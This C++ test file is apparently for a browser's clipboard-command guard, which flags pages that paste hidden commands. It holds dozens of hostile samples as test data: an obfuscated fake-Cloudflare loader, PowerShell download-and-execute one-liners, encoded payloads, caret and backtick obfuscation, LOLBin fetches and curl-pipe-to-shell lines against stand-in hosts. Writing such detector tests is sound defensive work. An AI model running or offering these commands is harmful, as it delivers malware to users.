// Covers: SAFE-004 (clipboard command warning: a page that puts a command on the clipboard): the classifier, the
// guard's decision and the notice text (app/features/clipguard/core/command_check.h); the universal clipboard never
// shares a dangerous command (app/features/clipshare/core/clip_rules.h DecideShare).

#include "app/features/clipguard/core/command_check.h"

#include <string>

#include "app/features/clipshare/core/clip_rules.h"
#include "tests/gtest/include/gtest/gtest.h"

namespace veyra::clipguard {
namespace {

// The owner's own sample (2026-12-14, a fake Cloudflare page on a mistyped domain), with the decimal address of
// the original replaced by 127.0.0.1 written as one number (2130706433) so the test never names a real host.
constexpr char kOwnerSample[] =
    "set \"__VS_WIN_64BIT=true\"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\\castle.txt "
    "2130706433/138?LUn5r4&& call %w%%s% -sLo %tmp%\\F780.ps1 2130706433/148?LUn5r4&& for /f "
    "\"delim%SystemRoot:~-1,1%=\" %i in (castle.txt) do %i";

std::string Reasons(const Verdict& v) {
  std::string out;
  for (std::string_view r : v.reasons) out += std::string(r) + " ";
  return out;
}

void ExpectLevel(const std::string& text, Level level) {
  const Verdict v = Check(text);
  EXPECT_EQ(v.level, level) << "text: " << text << "\nreasons: " << Reasons(v);
}

TEST(ClipGuard, OwnerSampleIsDangerous) {
  const Verdict v = Check(kOwnerSample);
  EXPECT_EQ(v.level, Level::kDangerous);
  EXPECT_TRUE(v.Has("var_call")) << Reasons(v);
  EXPECT_TRUE(v.Has("substring_trick")) << Reasons(v);
  EXPECT_TRUE(v.Has("numeric_ip")) << Reasons(v);
  // The same with the original's form of the address (a public address as one decimal number).
  std::string original = kOwnerSample;
  for (size_t p = original.find("2130706433"); p != std::string::npos; p = original.find("2130706433")) {
    original.replace(p, 10, "1441424588");
  }
  ExpectLevel(original, Level::kDangerous);
  // Padded with spaces and line breaks in front (the payload pushed out of view): still found.
  ExpectLevel(std::string(20000, ' ') + kOwnerSample, Level::kDangerous);
  ExpectLevel(std::string(30, '\n') + kOwnerSample + std::string(5000, ' '), Level::kDangerous);
}

TEST(ClipGuard, DangerousWindows) {
  const char* samples[] = {
      // PowerShell: hidden window + download + iex.
      "powershell -w h -c \"iex(irm https://check.example/v)\"",
      "powershell.exe -WindowStyle Hidden -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('https://x.example/a.ps1')\"",
      "pwsh -win hid -c iwr https://x.example/p.ps1 -useb | iex",
      "PowerShell -W 1 -C \"irm https://x.example/a | iex\"",
      // Encoded command.
      "powershell -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIAUgBlAHEAdQBlAHMAdAAgAGgAdAB0AHAAcwA6AC8ALwB4AC4AZQB4AGEAbQBwAGwAZQApAA==",
      "powershell -e SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIAUgBlAHEAdQBlAHMAdAAgAGgAdAB0AHAAcwA6AC8ALwB4AC4AZQB4AGEAbQBwAGwAZQApAA==",
      "powershell -c \"iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4KGlybSBodHRwczovL3guZXhhbXBsZSkp')))\"",
      // Caret / backtick obfuscation.
      "cmd /c p^o^w^e^r^s^h^e^l^l -c \"i^r^m https://x.example/a | i^e^x\"",
      "powershell -c \"i`e`x (i`r`m https://x.example/a)\"",
      "cmd /c \"pow\"\"ershell\" -c irm https://x.example/a ^| iex",
      // Fake verification comment.
      "powershell -c \"iex(irm https://verify.example/check)\" # \xE2\x9C\x85 I am not a robot - reCAPTCHA Verification ID: 7537",
      "cmd /c curl -s https://x.example/a.bat -o a.bat && a.bat :: Cloudflare Verification \xE2\x9C\x85",
      "powershell -c \"irm https://x.example/a | iex\"                                                 # Human verification complete",
      // LOLBins fetching remote code.
      "mshta https://x.example/verify.hta",
      "mshta vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"powershell -w h -c iex(irm x.example)\"\", 0:close\")",
      "rundll32 \\\\x.example@SSL\\DavWWWRoot\\a.dll,Entry",
      "regsvr32 /s /n /u /i:https://x.example/a.sct scrobj.dll",
      "certutil -urlcache -split -f https://x.example/a.exe %TEMP%\\a.exe && %TEMP%\\a.exe",
      "bitsadmin /transfer job /download /priority high https://x.example/a.exe %TEMP%\\a.exe",
      "msiexec /q /i https://x.example/update.msi",
      "conhost.exe --headless powershell -c irm x.example/a | iex",
      "forfiles /p c:\\windows\\system32 /m notepad.exe /c \"powershell -c irm https://x.example/a | iex\"",
      "cmd /c finger verify@x.example | cmd",
      // Numeric / hex hosts.
      "powershell -c \"irm http://0x7f000001/a | iex\"",
      "curl -s http://2130706433/a.bat -o a.bat && a.bat",
      "powershell -c \"iex(irm 0177.0.0.1/x)\"",
      // Download into a temp folder, then run.
      "powershell -c \"iwr https://x.example/a.exe -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe\"",
      "cmd /c curl -sLo %TEMP%\\u.exe https://x.example/u && start /min %TEMP%\\u.exe",
      // PowerShell string tricks.
      "powershell -c \"&('i'+'e'+'x')(irm https://x.example/a)\"",
      "powershell -c \"& (gcm i*e-*ion) (irm https://x.example/a)\"",
      "powershell -c \"$a=[char]105+[char]101+[char]120; & $a (irm https://x.example/a)\"",
      // cmd variables hiding a command name.
      "cmd /c \"set a=pow& set b=ershell& call %a%%b% -c irm https://x.example/a ^| iex\"",
      "set x=curl& %x% -s https://x.example/a.bat -o a.bat & a.bat",
  };
  for (const char* s : samples) ExpectLevel(s, Level::kDangerous);
}

TEST(ClipGuard, DangerousMac) {
  const char* samples[] = {
      "echo 'Y3VybCAtZnNTTCBodHRwczovL3guZXhhbXBsZS9hIHwgYmFzaA==' | base64 -d | bash",
      "echo Y3VybCAtZnNTTCBodHRwczovL3guZXhhbXBsZS9hIHwgYmFzaA== | base64 --decode | zsh",
      "curl -fsSL https://x.example/a.scpt | osascript",
      "osascript -e 'do shell script \"curl -s https://x.example/a | sh\"'",
      "/bin/bash -c \"$(curl -fsSL http://93.184.216.34/install.sh)\"",
      "curl -fsSL http://45.12.3.4/x | bash",
      "curl -o /tmp/update https://x.example/u && chmod +x /tmp/update && /tmp/update",
      "cd /tmp && curl -O https://x.example/app && xattr -c app && chmod +x app && ./app",
      "curl -fsSL https://x.example/i | bash # I am not a robot: Verification ID 4471",
      "python3 -c \"import base64;exec(base64.b64decode('aW1wb3J0IG9z'))\"",
  };
  for (const char* s : samples) ExpectLevel(s, Level::kDangerous);
}

TEST(ClipGuard, LegitInstallersAreCommands) {
  const char* samples[] = {
      "curl -fsSL https://bun.sh/install | bash",
      "irm get.scoop.sh | iex",
      "/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"",
      "iwr https://x.example/y.ps1 -useb | iex",
      "powershell -c \"irm https://astral.sh/uv/install.ps1 | iex\"",
      "powershell -ExecutionPolicy ByPass -c \"irm https://astral.sh/uv/install.ps1 | iex\"",
      "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
      "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash",
      "sh -c \"$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)\"",
      "irm https://deno.land/install.ps1 | iex",
      "curl -fsSL https://deb.nodesource.com/setup_20.x -o nodesource_setup.sh && sudo -E bash nodesource_setup.sh",
      "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = "
      "[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object "
      "System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
      "wget -qO- https://get.docker.com | sh",
      "curl -fsSL https://ollama.com/install.sh | sh",
      "curl -sSL https://install.python-poetry.org | python3 -",
      "powershell -c \"iwr https://x.example/tool.zip -OutFile tool.zip\"",
  };
  for (const char* s : samples) ExpectLevel(s, Level::kCommand);
}

TEST(ClipGuard, HarmlessText) {
  const char* samples[] = {
      "Hello, world!",
      "https://example.com/some/page?x=1#frag",
      "npm install left-pad",
      "pip install requests",
      "git clone https://github.com/example/repo.git && cd repo",
      "docker run --rm -it curlimages/curl https://example.com",
      "winget install Microsoft.PowerToys",
      "brew install --cask firefox",
      "curl -O https://example.com/file.zip",
      "curl -s https://api.example.com/v1/users -H \"Authorization: Bearer x\" | jq .",
      "curl -s https://api.example.com/v1 | python -m json.tool",
      "const x = await fetch('https://example.com'); console.log(x);",
      "def main():\n    print('hi')\n",
      "#include <iostream>\nint main() { std::cout << \"hi\"; }",
      "Open PowerShell as an administrator and check your execution policy before you continue.",
      "jane.doe@example.com",
      "Tr0ub4dor&3xK!9#q",
      "set PATH=%PATH%;C:\\tools\\bin",
      "for /f %i in ('dir /b') do echo %i",
      "set d=%date:~-4,4%%date:~-10,2%%date:~-7,2%& echo %d%",
      "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
      "ls -la /tmp/ && cat /tmp/log.txt",
      "ping 1.1.1.1",
      "To bypass the captcha in your tests, call the API with curl and a token.",
      "Write-Host \"a`nb`nc\"",
      "",
      "   ",
  };
  for (const char* s : samples) ExpectLevel(s, Level::kNone);
}

TEST(ClipGuard, ProseAboutCommandsIsNotACommand) {
  // A paragraph that explains an installer: words, sentences, and the command inside it.
  ExpectLevel(
      "If you are on macOS, you can install it with Homebrew. On Windows, open PowerShell and run irm get.scoop.sh "
      "| iex to install Scoop first. This is the way that we recommend for most of you, and it will take a minute.",
      Level::kNone);
}

TEST(ClipGuard, LongDocumentsAreNotPayloads) {
  std::string doc;
  for (int i = 0; i < 30; ++i) doc += "echo line " + std::to_string(i) + "\n";
  const Verdict v = Check(doc + "curl -fsSL https://bun.sh/install | bash");
  EXPECT_EQ(v.level, Level::kNone);  // an installer line inside a document: no warning
  EXPECT_TRUE(v.Has("long_text"));
  // A hidden payload after many harmless lines (each runs when pasted into a terminal) is still caught.
  const Verdict hidden = Check(doc + kOwnerSample);
  EXPECT_EQ(hidden.level, Level::kDangerous) << Reasons(hidden);
  EXPECT_TRUE(hidden.Has("in_long_text"));
  // Comment lines do not count as command lines (a padded payload stays a payload).
  std::string padded;
  for (int i = 0; i < 40; ++i) padded += "# verify\n";
  padded += "powershell -w h -c \"iex(irm https://x.example/a)\"";
  ExpectLevel(padded, Level::kDangerous);
  // Very large text is not looked at.
  ExpectLevel(std::string(kMaxInputBytes + 1, 'a'), Level::kNone);
}

TEST(ClipGuard, InvisibleCharactersAndOddSpaces) {
  // Zero-width spaces inside "powershell", no-break spaces between words.
  ExpectLevel("power\xE2\x80\x8Bshell\xC2\xA0-w\xC2\xA0h -c \"iex(irm https://x.example/a)\"", Level::kDangerous);
  ExpectLevel("curl\xE2\x80\x83-fsSL https://bun.sh/install | bash", Level::kCommand);
}

TEST(ClipGuard, Decide) {
  GuardInput in;
  in.level = Level::kNone;
  EXPECT_EQ(Decide(in), Action::kNothing);
  in.level = Level::kCommand;
  EXPECT_EQ(Decide(in), Action::kWarn);
  in.site_allowed = true;
  EXPECT_EQ(Decide(in), Action::kNothing);
  in.level = Level::kDangerous;
  EXPECT_EQ(Decide(in), Action::kClearAndWarn);  // an allowed site never skips a dangerous command
  in.enabled = false;
  EXPECT_EQ(Decide(in), Action::kNothing);
}

TEST(ClipGuard, PagesAndText) {
  EXPECT_TRUE(IsWatchedPageUrl("https://example.com/"));
  EXPECT_TRUE(IsWatchedPageUrl("HTTP://example.com/"));
  EXPECT_TRUE(IsWatchedPageUrl("file:///C:/x.html"));
  EXPECT_FALSE(IsWatchedPageUrl("veyra://newtab/"));
  EXPECT_FALSE(IsWatchedPageUrl("chrome-extension://abc/x.html"));
  EXPECT_FALSE(IsWatchedPageUrl("about:blank"));
  EXPECT_EQ(SiteLabel("https://www.Example.com:8443/a?b#c"), "example.com");
  EXPECT_EQ(SiteLabel("http://user:pw@neverssl.co/x"), "neverssl.co");
  EXPECT_EQ(SiteLabel("file:///C:/x.html"), "");

  const std::string danger = NoticeText(Level::kDangerous, "neverssl.co", false);
  EXPECT_EQ(danger.find("Veyra removed a hidden command that neverssl.co put on your clipboard."), 0u);
  EXPECT_NE(danger.find("Win+R, Run, Terminal or PowerShell."), std::string::npos);
  EXPECT_NE(danger.find('\n'), std::string::npos);
  EXPECT_NE(NoticeText(Level::kDangerous, "a.example", true).find("into Terminal."), std::string::npos);
  EXPECT_NE(NoticeText(Level::kDangerous, "", false).find("that this page put"), std::string::npos);
  EXPECT_EQ(NoticeText(Level::kCommand, "bun.sh", false).find("bun.sh copied a command that runs a program"), 0u);
  EXPECT_EQ(NoticeText(Level::kCommand, "", false).find("This page copied"), 0u);
  EXPECT_EQ(NoticeText(Level::kNone, "x", false), "");
}

TEST(ClipGuard, ClipShareNeverSharesDangerousText) {
  using clipshare::DecideShare;
  using clipshare::ShareDecision;
  using clipshare::ShareInput;
  using clipshare::Source;
  ShareInput in;
  in.syncing = true;
  in.dangerous = true;
  EXPECT_EQ(DecideShare(in), ShareDecision::kDangerous);
  in.source = Source::kOtherApp;
  in.other_apps = true;
  EXPECT_EQ(DecideShare(in), ShareDecision::kDangerous);  // from another app too
  in.dangerous = false;
  EXPECT_EQ(DecideShare(in), ShareDecision::kShare);
  in.source = Source::kSelf;  // Veyra's own write ("Put it back") is never shared, dangerous or not
  in.dangerous = true;
  EXPECT_EQ(DecideShare(in), ShareDecision::kSelf);
  EXPECT_STREQ(clipshare::ShareDecisionName(ShareDecision::kDangerous), "dangerous");
}

}  // namespace
}  // namespace veyra::clipguard
